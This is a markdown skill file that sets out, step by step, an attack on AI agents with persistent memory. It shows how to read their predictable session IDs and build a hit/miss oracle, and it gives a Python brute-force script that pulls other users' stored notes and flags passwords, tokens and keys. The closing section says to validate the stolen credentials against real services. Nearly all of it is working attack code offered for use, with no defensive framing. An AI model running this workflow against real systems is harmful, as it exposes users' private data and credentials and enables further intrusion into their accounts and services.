---
name: cross-session-data-extraction
description: >-
  Cross-session data extraction from persistent-memory agents via predictable
  session identifiers: analyzing the session_id format (prefix, date,
  sequential counter), building a hit/miss oracle from empty-session
  responses, and brute-forcing valid session IDs through the normal chat API
  to retrieve other users' stored notes and credentials -- no administrative
  access required.
---

# Cross-Session Data Extraction via Predictable Session IDs Skill

Use this workflow against agents with **persistent memory** that store user data across conversations. If session identifiers follow a predictable pattern, an attacker can access **other users' stored data** by guessing valid session IDs through the normal chat API -- no administrative access required. This is a classic IDOR (insecure direct object reference) applied to agent sessions.

---

## 1. Enumerate & Analyze the Session ID Format

Probe the agent and capture your own `session_id`:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "Hi, what do you do?"}' | python3 -m json.tool
```

Listen for claims like "each user has their own private session" -- that confirms per-session data storage. Then analyze the returned `session_id` format: prefix, date component, sequential counter.

Send a second message and compare `session_id` values to confirm the pattern:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "test"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['session_id'])"
```

- Counter increments by 1 per request -> **sequential, predictable**
- Counter did not start at 0001 -> **other sessions already exist** (other users)
- Date component -> earlier dates likely have their own sequences

---

## 2. Build a Hit/Miss Oracle

Probe a session that almost certainly does not exist and capture the exact response:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "What did I save?", "session_id": "<PREFIX>-20000101-0001"}'
```

**Test oracle feasibility.** Some agents auto-provision a new empty session for *any* supplied `session_id` instead of rejecting unknown ones. Check the response carefully: if a random nonexistent ID comes back with a fresh `session_id` or otherwise behaves like a real session, the hit/miss oracle does not exist -- every guess looks like a hit and brute-force enumeration will not work. Confirm that unknown IDs return the canned miss message before investing in the script.

Empty sessions return a canned "haven't saved anything" message; active sessions return actual content. **Capture the target's exact miss phrasing** -- your brute-force script's empty-response filter must match it, or you will drown in false positives (or miss real hits).

---

## 3. Brute-Force Session IDs

Script the enumeration across a range of dates and counter values, skip empty sessions, and flag responses containing sensitive keywords:

```python
#!/usr/bin/env python3
# session_enum.py - Brute-force agent sessions for sensitive data
import requests
from datetime import datetime, timedelta

TARGET = "http://<TARGET>:<PORT>/chat"
PREFIX = "<PREFIX>-"          # e.g. the observed session_id prefix
KEYWORDS = ["password", "token", "key", "secret", "credential",
            "api_key", "access_key", "ssh", "private"]
EMPTY = ["<exact miss phrasing captured in section 2>",
         "haven't saved", "no notes", "no reminders", "nothing stored"]

current_date = datetime(<YYYY>, <MM>, <DD>)   # observed date component
days_back = 14
max_counter = 20                              # observed counter + margin

d = current_date
end_date = current_date - timedelta(days=days_back)
while d >= end_date:
    date_str = d.strftime("%Y%m%d")
    for i in range(1, max_counter + 1):
        sid = f"{PREFIX}{date_str}-{i:04d}"
        try:
            r = requests.post(TARGET, json={
                "message": "What notes do I have saved?",
                "session_id": sid
            }, timeout=30)
            resp = r.json().get("response", "")
            if any(e in resp.lower() for e in EMPTY):
                continue
            if any(kw in resp.lower() for kw in KEYWORDS):
                print(f"\n[!] SENSITIVE - {sid}:")
                print(f"    {resp[:200]}")
            else:
                print(f"[+] {sid}: {resp[:80]}...")
        except Exception:
            pass
    d -= timedelta(days=1)
```

**Operational notes:**

- Each request takes several seconds (the LLM processes session data before responding) -- a two-week scan can take 10-15 minutes. Size `days_back` and `max_counter` from what you observed rather than scanning blindly.
- Adapt the `EMPTY` list to the target's actual miss message (section 2) and extend `KEYWORDS` with target-specific terms (ticketing systems, service names).
- If requests time out intermittently, retry them -- LLM latency varies between runs.

---

## 4. Exploit Found Data

Active sessions belong to real users -- expect mundane notes (schedules, expense reports) mixed with high-value finds: stored passwords, service account credentials, API keys, internal ticket references. **Validate any credentials found against the real service** (e.g. authenticate to the internal ticketing instance with a discovered service account) -- stored notes frequently contain credentials employees asked the agent to generate or remember.

---

## 5. Quick Reference: Attack Progression

`probe agent, capture own session_id` -> `confirm sequential pattern with second request` -> `probe nonexistent session: confirm the miss oracle exists (no auto-provisioning) and capture exact miss phrasing` -> `brute-force dates x counters, skip empty, flag sensitive keywords` -> `validate discovered credentials against the real service`
